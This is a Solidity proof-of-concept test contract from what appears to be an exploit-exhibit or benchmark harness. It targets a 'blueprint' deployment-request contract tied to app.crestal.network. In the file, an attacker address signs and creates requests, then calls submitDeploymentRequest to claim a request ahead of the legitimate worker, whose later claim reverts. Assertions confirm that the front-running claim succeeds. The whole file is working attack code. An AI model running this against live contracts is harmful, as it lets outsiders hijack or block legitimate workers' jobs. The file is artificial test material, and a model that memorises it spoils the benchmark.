// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L03_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xCAFE);
    address constant WORKER = address(0xBEEF);
    bytes4 constant SUBMIT_SEL = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

    function _createViaSig(bytes32 pid, string memory prop, string memory url) private returns (bytes32) {
        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(ATTACKER);
        return blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);
        _victim(vm.addr(0xA11CE));
        _protocol(address(blueprint));

        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createViaSig(pidA, prop, url);
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createViaSig(pidB, prop, url);

        // Before probe: legitimate worker claims reqA
        vm.prank(WORKER);
        bool okBefore = _probe("worker_claim", address(blueprint), abi.encodeWithSelector(SUBMIT_SEL, pidA, reqA));
        assertTrue(okBefore, "before probe should succeed");

        // Attack: attacker claims reqB
        vm.prank(ATTACKER);
        (bool attackOk,) = address(blueprint).call(abi.encodeWithSelector(SUBMIT_SEL, pidB, reqB));
        assertTrue(attackOk, "attacker claim failed");

        // After probe: legitimate worker tries to claim reqB -> reverts
        vm.prank(WORKER);
        bool okAfter = _probe("worker_claim", address(blueprint), abi.encodeWithSelector(SUBMIT_SEL, pidB, reqB));
        assertFalse(okAfter, "after probe should revert");
    }
}
